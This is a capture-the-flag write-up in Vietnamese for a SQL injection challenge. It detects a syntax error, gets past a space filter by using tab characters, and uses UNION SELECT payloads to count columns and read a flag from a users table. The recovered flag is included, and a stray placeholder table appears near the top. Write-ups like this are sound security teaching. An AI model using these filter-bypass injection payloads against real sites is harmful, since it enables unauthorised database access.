# SQLi Bypass WAF
| Category | Web Exploitation |
| Vulnerability | SQL Injection |
| Trái | Giữa | Phải |
|:-----|:----:|-----:|
| A    | B    | C    |
| 10   | 20   | 30   |
## Solution
Đọc tên bài là **SQLi Bypass WAF** thì có thể suy nghĩ đến **SQL Injection**

Kiểm thử bằng việc nhập `'` vào ô tìm kiếm thì thấy xuất hiện lỗi cú pháp

<img width="1103" height="298" alt="image" src="https://github.com/user-attachments/assets/75c1628a-d603-423a-8fce-f34cf03ac93a" />

⟹ Trang web có lỗ hỏng **SQL Injection**

Giải nén file `sqli_bypass_waf.tar` bằng lệnh
```
tar -xvf sqli_bypass_waf.tar
```

Truy cập vào file `app.py` thì thấy flag nằm trong table `users`

<img width="310" height="187" alt="image" src="https://github.com/user-attachments/assets/661d41df-4e3a-4b3f-89de-6f02cbbe7424" />


Ta thấy ô tìm kiếm chặn phím **space** nên có thể thay thế bằng phím **tab** vì không chặn `\t`

  <img width="425" height="45" alt="image" src="https://github.com/user-attachments/assets/4055e23e-0f04-404a-bac7-cb864333dffc" />
  
Sử dụng payload sau với số lượng giá trị `null` tăng dần để kiểm tra số lượng cột của câu truy vấn gốc vì `null` có thể sử dụng cho mọi kiểu dữ liệu

```
'	union  select  null  from	users--
```

Sau khi thử với 4 giá trị `null`  thì trang web hết bị lỗi cú pháp

```
'	union	select	null,null,null,null	from	users--
```

Thử thay cột flag với từng cột trong payload để kiểm tra cột nào có thể hiển thị flag

```
'	union	select	null,null,null,flag	from	users--
```

<img width="1123" height="366" alt="image" src="https://github.com/user-attachments/assets/2268b262-248a-4169-b311-1df61565db11" />

## Flag
W1{i_miss_kaori}
